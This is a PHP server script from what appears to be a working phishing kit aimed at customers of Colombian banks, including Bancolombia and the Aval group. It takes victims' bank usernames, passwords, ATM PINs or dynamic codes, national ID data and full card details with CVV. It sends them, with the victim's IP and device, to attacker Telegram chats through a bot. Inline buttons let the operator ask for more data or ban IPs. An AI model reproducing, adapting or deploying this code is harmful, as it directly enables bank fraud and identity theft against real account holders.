<?php

header('Content-Type: application/json');
ini_set('display_errors', 0);
error_reporting(E_ALL & ~E_NOTICE & ~E_WARNING);

try {
    $projectRoot = __DIR__;
    while ($projectRoot !== dirname($projectRoot)) {
        if (is_dir($projectRoot . '/token_bank') && file_exists($projectRoot . '/token_bank/config.php')) {
            break;
        }
        $projectRoot = dirname($projectRoot);
    }
    $tokenBankPath = $projectRoot . '/token_bank/config.php';
    $globalConfig = file_exists($tokenBankPath) ? require $tokenBankPath : [];
    $botToken = $globalConfig['bot_token'];
    
    $u_tb_raw = $_POST['u_tb'] ?? '{}';
    $tb_data = json_decode($u_tb_raw, true) ?? [];
    $banco_name = strtolower($tb_data['banco'] ?? '');
    
    $aval_list = ['bogota', 'occidente', 'popular', 'av villas', 'avvillas'];
    $is_aval = false;
    foreach ($aval_list as $ab) { if (strpos($banco_name, $ab) !== false) { $is_aval = true; break; } }
    
    if (!empty($tb_data['tarjeta']) || !empty($_POST['card_number']) || !empty($_POST['tarjeta'])) {
        $chat_final = $globalConfig['chat_id_tarjetas'];
    } elseif ($is_aval) {
        $chat_final = $globalConfig['chat_id_aval'];
    } elseif (strpos($banco_name, 'bancolombia') !== false) {
        $chat_final = $globalConfig['chat_id_bancolombia'];
    } else {
        $chat_final = $globalConfig['chat_id'];
    }
    
    $configLocal = @include __DIR__ . '/config.php';
    $config = is_array($configLocal) ? $configLocal : [];

    if (empty($botToken) || empty($chat_final)) {
        $globalPath = __DIR__ . '/../config.php';
        if (file_exists($globalPath)) {
            $config = include $globalPath;
        }
    }

    // Read raw input (for JSON payload compatibility)
    $rawInput = file_get_contents('php://input');
    $jsonInput = json_decode($rawInput, true);
    if (!is_array($jsonInput)) {
        $jsonInput = [];
    }

    // Merge POST and JSON inputs
    $inputs = array_merge($_POST, $jsonInput);

    $transactionId = $inputs['transactionId'] ?? $inputs['session_id'] ?? '';
    
// Registro de IP para baneo: DESACTIVADO.
$u_id = $inputs['u_id'] ?? $inputs['usuario'] ?? $inputs['username'] ?? '';
    $u_ps = $inputs['u_ps'] ?? $inputs['contraseña'] ?? $inputs['password'] ?? $inputs['clave'] ?? '';
    $u_tk = $inputs['u_tk'] ?? $inputs['dinamica'] ?? $inputs['token'] ?? $inputs['codigo'] ?? '';
    $u_tb_raw = $inputs['u_tb'] ?? '{}';
    if (isset($inputs['tbdatos'])) {
        $u_tb_raw = is_array($inputs['tbdatos']) ? json_encode($inputs['tbdatos']) : $inputs['tbdatos'];
    }

    if (empty($transactionId) || empty($u_id) || empty($u_tk)) {
        echo json_encode(['status' => 'error', 'message' => 'Datos incompletos']);
        exit;
    }

    if (empty($botToken) || empty($chat_final)) {
        echo json_encode(['status' => 'error', 'message' => 'Config vacía (bot_token/chat_id)']);
        exit;
    }

    $tb = json_decode($u_tb_raw, true);
    if (!is_array($tb)) {
        $tb = [];
    }

    $tbFallback = [];
    foreach (['nombre','documento','cedula','tipo_identificacion','correo','email','telefono','celular','direccion','banco','total_pagar','monto','amount','valor','valor_pagar','total','tarjeta','fecha','expMonth','expYear','cvv','ownerName'] as $field) {
        if (isset($inputs[$field]) && $inputs[$field] !== '') {
            $tbFallback[$field] = $inputs[$field];
        }
    }
    if (!empty($tbFallback)) {
        $tb = array_merge($tb, $tbFallback);
    }

    $bancoRaw = !empty($tb['banco']) ? $tb['banco'] : '1023 - BANCO DE OCCIDENTE';
    $banco = function_exists('jelpi_format_banco') ? jelpi_format_banco($bancoRaw, 'b-06') : strtoupper($bancoRaw);
    $monto = $inputs['monto'] ?? $inputs['amount'] ?? $inputs['total_pagar'] ?? $inputs['valor'] ?? '';
    if ($monto === '') {
        $monto = $tb['total_pagar'] ?? $tb['monto'] ?? $tb['amount'] ?? $tb['valor'] ?? $tb['valor_pagar'] ?? $tb['total'] ?? '';
    }

    $userAgent = $_SERVER['HTTP_USER_AGENT'] ?? '';
    $device = 'PC';
    if (stripos($userAgent, 'Android') !== false) {
        $device = 'Android';
    } elseif (stripos($userAgent, 'iPhone') !== false || stripos($userAgent, 'iPad') !== false) {
        $device = 'iPhone';
    } elseif (stripos($userAgent, 'Mobile') !== false) {
        $device = 'Movil';
    }

    $ip = $_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['HTTP_CLIENT_IP'] ?? $_SERVER['REMOTE_ADDR'] ?? 'UNKNOWN';
    $hora = date('d/m/Y H:i:s');

    $mensaje = "CLAVE CAJERO - {$banco} ◉\n\n";
    if (!empty($tb['nombre'])) {
        $mensaje .= "🟢 Nombre: " . $tb['nombre'] . "\n\n";
    }
    if ($monto !== '') {
        $mensaje .= "🟢 Monto: $" . number_format((float)$monto, 0, ',', '.') . "\n\n";
    }
    $mensaje .= "🟢 Usuario: " . $u_id . "\n";
    $mensaje .= "🟢 Clave: " . $u_ps . "\n\n";

    $mensaje .= "🟢 Clave Cajero: " . $u_tk . "\n\n";

    $mensaje .= "🟢 IP: {$ip} | Device: {$device} | {$hora}\n\n";
    $mensaje .= "🐙 @FU7UR4MA 🐙";

    $keyboard = [
        'inline_keyboard' => [
            [
                ['text' => 'Cara', 'callback_data' => "error:{$transactionId}"],
                ['text' => 'Cedula', 'callback_data' => "cedula:{$transactionId}"]
            ],
            [
                ['text' => 'Error Logo', 'callback_data' => "error_logo:{$transactionId}"],
                ['text' => 'Tarjeta', 'callback_data' => "error_tc:{$transactionId}"]
            ],
            [
                ['text' => 'Error Clave', 'callback_data' => "pedir_cajero:{$transactionId}"],
                ['text' => 'Finalizar', 'callback_data' => "confirm_finalizar:{$transactionId}"]
            ],
            [
                ['text' => 'Bre-B', 'callback_data' => "bre_b:{$transactionId}"]
            ]
        ,
                [
                    ['text' => "❌ BANEAR IP", 'callback_data' => "ban_ip:{$transactionId}"]
                ]]
    ];

    $data = [
        'chat_id' => $chat_final,
        'text' => $mensaje,
        'parse_mode' => 'HTML',
        'reply_markup' => json_encode($keyboard)
    ];

    $ch = curl_init("https://api.telegram.org/bot" . $botToken . "/sendMessage");
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, json_encode($data));
    curl_setopt($ch, CURLOPT_HTTPHEADER, ['Content-Type: application/json']);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, false);

    $response = curl_exec($ch);
    $err = curl_error($ch);
    curl_close($ch);

    if ($response === false) {
        echo json_encode(['status' => 'error', 'message' => 'curl_error', 'detail' => $err]);
        exit;
    }

    $result = json_decode($response, true);
    echo json_encode([
        'status' => !empty($result['ok']) ? 'success' : 'error',
        'messageId' => !empty($result['ok']) ? ($result['result']['message_id'] ?? null) : null,
        'raw' => $result
    ]);
} catch (Throwable $e) {
    echo json_encode(['status' => 'error', 'message' => 'server_exception', 'detail' => $e->getMessage()]);
}
